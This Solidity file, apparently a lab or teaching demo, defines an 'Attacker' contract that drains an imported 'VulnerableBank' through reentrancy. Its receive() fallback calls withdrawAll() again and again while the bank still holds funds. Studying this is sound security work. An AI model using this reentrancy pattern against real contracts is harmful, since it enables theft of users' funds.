// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableBank.sol";

contract Attacker {
    VulnerableBank public bank;

    constructor(VulnerableBank whichBank) {
        bank = whichBank;
    }

    function attack() public payable {
        bank.deposit{value: msg.value}();
        bank.withdrawAll();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdrawAll();
        }
    }
}
